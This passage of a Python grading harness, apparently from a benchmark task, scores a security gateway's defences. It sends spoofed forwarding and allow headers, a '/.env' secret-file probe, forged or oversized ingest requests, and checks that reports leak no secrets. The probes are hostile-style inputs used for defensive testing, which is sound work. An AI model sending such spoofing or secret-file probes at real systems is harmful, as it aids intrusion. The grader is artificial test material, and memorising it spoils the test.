    st_chk_w, _, _, _ = http_request(
        env.host,
        env.check_port,
        "POST",
        "/_haldir/ingest/waf-alert",
        headers={"Content-Type": "application/json"},
        body=b"{}",
        timeout=_FAST_TIMEOUT,
    )
    plane_iso_ok = st_chk_m == 404 and st_chk_w == 404
    spoof_subchecks.append(("check_plane_404", plane_iso_ok))

    # (iv) Oversized >64 KiB ingest body -> 413 Payload Too Large
    oversized_body = b"{" + (b" " * (65 * 1024)) + b"}"
    st_413, _, _, _ = http_request(
        env.host,
        env.admin_port,
        "POST",
        "/_haldir/ingest/waf-alert",
        headers={
            "Content-Type": "application/json",
            "X-Haldir-Signature-256": hmac_sha256_sig(env.ingest_secret, oversized_body),
        },
        body=oversized_body,
        timeout=_FAST_TIMEOUT,
    )
    oversized_ok = st_413 == 413
    spoof_subchecks.append(("oversized_413", oversized_ok))

    # (v) Shared-NAT GET -> POST JSON method-invariant containment persistence
    nat_shift_ip = "192.0.2.95"
    shift_get_hdrs = {
        "X-Forwarded-For": nat_shift_ip,
        "User-Agent": "MethodShiftBot/1.0",
        "Accept": "*/*",
    }
    st_sget, _, _, _ = http_request(
        env.host, env.http_port, "GET", "/.env", headers=shift_get_hdrs, timeout=_FAST_TIMEOUT
    )
    hb_spost = env.upstream.get_hits()
    shift_post_hdrs = {
        "X-Forwarded-For": nat_shift_ip,
        "User-Agent": "MethodShiftBot/1.0",
        "Accept": "*/*",
        "Content-Type": "application/json",
    }
    st_spost, _, b_spost, ms_spost = http_request(
        env.host,
        env.http_port,
        "POST",
        "/api/orders",
        headers=shift_post_hdrs,
        body=b'{"order":"evade"}',
        timeout=_TARPIT_TIMEOUT,
    )
    t_spost = _decode(b_spost)
    if st_spost == 200 and _is_generic_maze_or_decoy(t_spost):
        passive_payloads.append(("nat_get_post_tarpit", t_spost))
    # Legitimate peer on SAME IP with different UA still reaches upstream on POST
    hb_legit = env.upstream.get_hits()
    st_legit_post, _, _, _ = http_request(
        env.host,
        env.http_port,
        "POST",
        "/api/orders",
        headers={
            "X-Forwarded-For": nat_shift_ip,
            "User-Agent": "LegitPostBrowser/2.0",
            "Accept": "application/json",
            "Content-Type": "application/json",
        },
        body=b'{"order":"real"}',
        timeout=_FAST_TIMEOUT,
    )
    method_shift_ok = (
        st_sget == 403
        and (hb_legit - hb_spost) == 0
        and st_spost == 200
        and _is_generic_maze_or_decoy(t_spost)
        and st_legit_post == 200
        and (env.upstream.get_hits() - hb_legit) == 1
    )
    spoof_subchecks.append(("nat_get_to_post", method_shift_ok))

    # (vi) Optional Nginx spoofed X-Haldir-Action: allow check
    nginx_detail = "skipped (nginx unavailable)"
    if nginx is not None:
        nginx_ip = "198.51.100.135"
        _send_waf_alert(
            env,
            {
                "source": "modsecurity",
                "rule_id": "999901",
                "category": "sqli",
                "client_ip": nginx_ip,
                "action": "drop",
            },
        )
        hb_ngx = env.upstream.get_hits()
        st_ngx, _, _, _ = http_request(
            nginx.host,
            nginx.port,
            "GET",
            "/api/orders",
            headers={
                "X-Forwarded-For": nginx_ip,
                "X-Haldir-Action": "allow",
                "X-Haldir-Decision": "allow",
                "User-Agent": "NginxSpoofProbe/1.0",
            },
            timeout=_FAST_TIMEOUT,
        )
        nginx_ok = st_ngx == 403 and (env.upstream.get_hits() - hb_ngx) == 0
        spoof_subchecks.append(("nginx_spoof_header", nginx_ok))
        nginx_detail = f"nginx_spoof={nginx_ok} (status={st_ngx})"

    spoof_passed = sum(1 for _k, v in spoof_subchecks if v)
    spoof_pts = 5.0 * (spoof_passed / len(spoof_subchecks))
    p4_checks.append(
        CheckResult(
            id="P4.spoofing_isolation",
            pillar="security_boundary",
            name="XFF anti-spoofing, HMAC 401, plane isolation, 413 & NAT GET->POST",
            passed=(spoof_passed == len(spoof_subchecks)),
            detail=(
                f"xff_rtl={xff_ok}, forged_hmac={forged_hmac_ok}, "
                f"check_404={plane_iso_ok}, body_413={oversized_ok}, "
                f"nat_get_post={method_shift_ok}, {nginx_detail}"
            ),
            latency_ms=ms_spost,
            category="security_boundary",
        )
    )

    # 4c. Passive Boundary + Allowlist Precedence + Forensic Report Zero-Secret (6.0 pts)
    # (i) Passive boundary scan (2.0 pts) + Disqualifier PASSIVE_BOUNDARY_VIOLATION
    passive_violations = _scan_passive_boundary(passive_payloads, allowed_hosts)
    passive_ok = len(passive_violations) == 0
    if not passive_ok:
        disqualifiers.append(
            Disqualifier(
                code="PASSIVE_BOUNDARY_VIOLATION",
                reason="Deception or maze payload contained forbidden active command or outbound URL",
                evidence="; ".join(passive_violations[:3]),
            )
        )
    p4_checks.append(
        CheckResult(
            id="P4.passive_boundary",
            pillar="security_boundary",
            name="Strictly passive boundary across all decoy & maze payloads",
            passed=passive_ok,
            detail=(
                f"scanned {len(passive_payloads)} payloads, "
                f"violations={len(passive_violations)}"
            ),
            category="passive_boundary",
        )
    )

    # (ii) Allowlist precedence (2.0 pts) + Disqualifier ALLOWLIST_VIOLATION
    allow_ip = "10.99.0.5"
    st_awaf, _, b_awaf, _ = _send_waf_alert(
        env,
        {
            "source": "cloudflare",
            "rule_id": "1001",
            "category": "ssrf",
            "client_ip": allow_ip,
            "action": "drop",
        },
    )
    awaf_status_ok = False
    if st_awaf == 202:
        try:
            awaf_json = json.loads(_decode(b_awaf))
            awaf_status_ok = awaf_json.get("status") == "allowlisted_audit_only"
        except json.JSONDecodeError:
            awaf_status_ok = False
    hb_allow = env.upstream.get_hits()
    st_allow_get, _, _, _ = http_request(
        env.host,
        env.http_port,
        "GET",
        "/api/orders",
        headers={"X-Forwarded-For": allow_ip, "User-Agent": "AllowlistOps/1.0"},
        timeout=_FAST_TIMEOUT,
    )
    st_allow_chk, h_allow_chk, _, _ = http_request(
        env.host,
        env.check_port,
        "GET",
        "/_haldir/check",
        headers={"X-Forwarded-For": allow_ip, "X-Forwarded-Uri": "/api/orders"},
        timeout=_FAST_TIMEOUT,
    )
    allowlist_ok = (
        awaf_status_ok
        and st_allow_get == 200
        and (env.upstream.get_hits() - hb_allow) == 1
        and st_allow_chk == 200
        and h_allow_chk.get("x-haldir-decision") == "allow"
    )
    if not allowlist_ok:
        disqualifiers.append(
            Disqualifier(
                code="ALLOWLIST_VIOLATION",
                reason="Allowlisted IP 10.99.0.5 was not preserved as allowlisted_audit_only / 200 OK",
                evidence=(
                    f"waf_status_ok={awaf_status_ok} (http={st_awaf}), "
                    f"http_get={st_allow_get}, check={st_allow_chk}"
                ),
            )
        )
    p4_checks.append(
        CheckResult(
            id="P4.allowlist_precedence",
            pillar="security_boundary",
            name="Allowlist precedence over WAF drop & canary alerts",
            passed=allowlist_ok,
            detail=(
                f"waf_audit_only={awaf_status_ok}, proxy_get={st_allow_get}, "
                f"check_decision={h_allow_chk.get('x-haldir-decision', '')}"
            ),
            category="allowlist",
        )
    )

    # (iii) Forensic report & zero-secret check (2.0 pts) + Disqualifier SECRET_LEAK
    # Brief pause so async SQLite trip persistence flushes cleanly.
    time.sleep(0.5)
    rep_json_res = subprocess.run(
        [
            env.binary_path,
            "report",
            "--config",
            str(env.config_path),
            "--format",
            "json",
        ],
        capture_output=True,
        text=True,
        timeout=15.0,
        check=False,
    )
    rep_md_res = subprocess.run(
        [
            env.binary_path,
            "report",
            "--config",
            str(env.config_path),
            "--format",
            "markdown",
        ],
        capture_output=True,
        text=True,
        timeout=15.0,
        check=False,
    )
    report_counts_ok = False
    rep_summary: dict[str, Any] = {}
    if rep_json_res.returncode == 0:
        try:
            rep_obj = json.loads(rep_json_res.stdout)
            rep_summary = rep_obj.get("summary", {})
            report_counts_ok = (
                int(rep_summary.get("exploit_trap_events", 0)) >= 1
                and int(rep_summary.get("waf_bridge_events", 0)) >= 1
                and int(rep_summary.get("ai_agents_trapped", 0)) >= 1
                and int(rep_summary.get("defender_llm_calls", 1)) == 0
            )
        except json.JSONDecodeError:
            report_counts_ok = False

    secret_needles: list[tuple[str, str]] = [
        ("ingest_secret", env.ingest_secret),
        ("webhook_secret", env.webhook_secret),
    ]
    node_key_path = env.data_dir / "haldir-node.key"
    if node_key_path.is_file():
        nk = node_key_path.read_text(encoding="utf-8", errors="replace").strip()
        if len(nk) >= 8:
            secret_needles.append(("node_key", nk))
    for idx, s in enumerate(db_secrets):
        secret_needles.append((f"db_canary_secret_{idx}", s))
    for idx, s in enumerate(imds_secrets_to_guard):
        secret_needles.append((f"imds_canary_{idx}", s))

    combined_report_text = rep_json_res.stdout + "\n" + rep_md_res.stdout
    leaked_labels: list[str] = []
    for label, needle in secret_needles:
        if len(needle) >= 8 and needle in combined_report_text:
            leaked_labels.append(label)

    zero_secret_ok = len(leaked_labels) == 0 and rep_md_res.returncode == 0
    if leaked_labels:
        disqualifiers.append(
            Disqualifier(
                code="SECRET_LEAK",
                reason="Raw cryptographic secret or canary credential leaked into `haldir report` output",
                evidence=f"leaked_fields={','.join(leaked_labels)}",
            )
        )
    p4_checks.append(
        CheckResult(
            id="P4.forensic_report_zero_secret",
            pillar="security_boundary",
            name="Forensic report telemetry & zero-secret leakage",
            passed=(report_counts_ok and zero_secret_ok),
            detail=(
                f"exploit={rep_summary.get('exploit_trap_events', 0)}, "
                f"waf={rep_summary.get('waf_bridge_events', 0)}, "
                f"ai_trapped={rep_summary.get('ai_agents_trapped', 0)}, "
                f"secret_leaks={len(leaked_labels)}"
            ),
            category="forensics",
        )
    )

    boundary_pts = (
        (2.0 if passive_ok else 0.0)
        + (2.0 if allowlist_ok else 0.0)
        + (2.0 if (report_counts_ok and zero_secret_ok) else 0.0)
    )
    p4_score = round(min(15.0, enc_pts + spoof_pts + boundary_pts), 2)
    pillar_4 = PillarScore(
        key="security_boundary",
        name="Security Boundary & Evasion",
        score=p4_score,
        max_points=15.0,
        metrics={
            "encoding_guards": f"{enc_passed}/{len(enc_cases)}",
            "spoof_guards": f"{spoof_passed}/{len(spoof_subchecks)}",
            "passive_violations": len(passive_violations),
            "secret_leaks": len(leaked_labels),
        },
        checks=p4_checks,
    )

    pillars = [pillar_1, pillar_2, pillar_3, pillar_4]
    return baseline_caught, baseline_total, confusion, pillars, disqualifiers
